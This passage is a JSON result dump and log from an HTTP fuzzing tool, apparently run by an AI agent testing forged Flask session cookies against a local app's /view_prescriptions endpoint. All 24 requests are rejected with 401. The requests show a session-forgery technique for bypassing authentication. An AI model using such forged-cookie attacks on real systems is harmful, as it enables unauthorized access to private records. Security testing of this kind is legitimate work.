      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 23,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 22,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.k_eOHjVJzZLEc5MJ26Q0vMnIsIc\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2896001448.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 18,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 23,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.g9mCLJ6KncXcRRKjvFMm2bcWe5c\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3943509991.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 18,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 24,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.gyIlZVLa1u1hwqH8xQBL67Zijy4\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1038837641.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3329549160.txt",
  "request_completed_count": 24,
  "request_count": 24,
  "request_sent_count": 24,
  "response_received_count": 24,
  "status_code_distribution": {
    "401": 24
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 24 requests, concurrent=5 ===
[info] [5/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=29ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [3/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=38ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [2/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=46ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [4/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=50ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [1/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=55ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [6/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [7/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [8/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [9/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [10/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [11/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=32ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [12/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [13/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=28ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [14/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [15/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=16ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [16/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [17/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [18/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=27ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [19/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=35ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [20/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=31ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [21/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=35ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [22/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [23/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [24/24] http://127.0.0.1:5003/view_prescriptions -> status=401, body=317 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3329549160.txt
[info] === Batch Request Summary ===
Total: 24, Sent: 24, Responses: 24, Filtered: 24, Transport errors: 0
Status distribution: map[401:24]

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /view_prescriptions | 401 | 317 | 55ms | not-in-include-code
2 | /view_prescriptions | 401 | 317 | 46ms | not-in-include-code
3 | /view_prescriptions | 401 | 317 | 38ms | not-in-include-code
4 | /view_prescriptions | 401 | 317 | 50ms | not-in-include-code
5 | /view_prescriptions | 401 | 317 | 29ms | not-in-include-code
6 | /view_prescriptions | 401 | 317 | 24ms | not-in-include-code
7 | /view_prescriptions | 401 | 317 | 24ms | not-in-include-code
8 | /view_prescriptions | 401 | 317 | 20ms | not-in-include-code
9 | /view_prescriptions | 401 | 317 | 20ms | not-in-include-code
10 | /view_prescriptions | 401 | 317 | 28ms | not-in-include-code
11 | /view_prescriptions | 401 | 317 | 32ms | not-in-include-code
12 | /view_prescriptions | 401 | 317 | 27ms | not-in-include-code
13 | /view_prescriptions | 401 | 317 | 28ms | not-in-include-code
14 | /view_prescriptions | 401 | 317 | 25ms | not-in-include-code
15 | /view_prescriptions | 401 | 317 | 16ms | not-in-include-code
16 | /view_prescriptions | 401 | 317 | 17ms | not-in-include-code
17 | /view_prescriptions | 401 | 317 | 25ms | not-in-include-code
18 | /view_prescriptions | 401 | 317 | 27ms | not-in-include-code
19 | /view_prescriptions | 401 | 317 | 35ms | not-in-include-code
20 | /view_prescriptions | 401 | 317 | 31ms | not-in-include-code
21 | /view_prescriptions | 401 | 317 | 35ms | not-in-include-code
22 | /view_prescriptions | 401 | 317 | 23ms | not-in-include-code
23 | /view_prescriptions | 401 | 317 | 18ms | not-in-include-code
24 | /view_prescriptions | 401 | 317 | 18ms | not-in-include-code

[info] multi-packet summary: requests=24, sent=24, responses=24, filtered=24, errors=0, status=map[401:24]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/29_do_http_request_test_forged_sessions_packet/manifest.json)
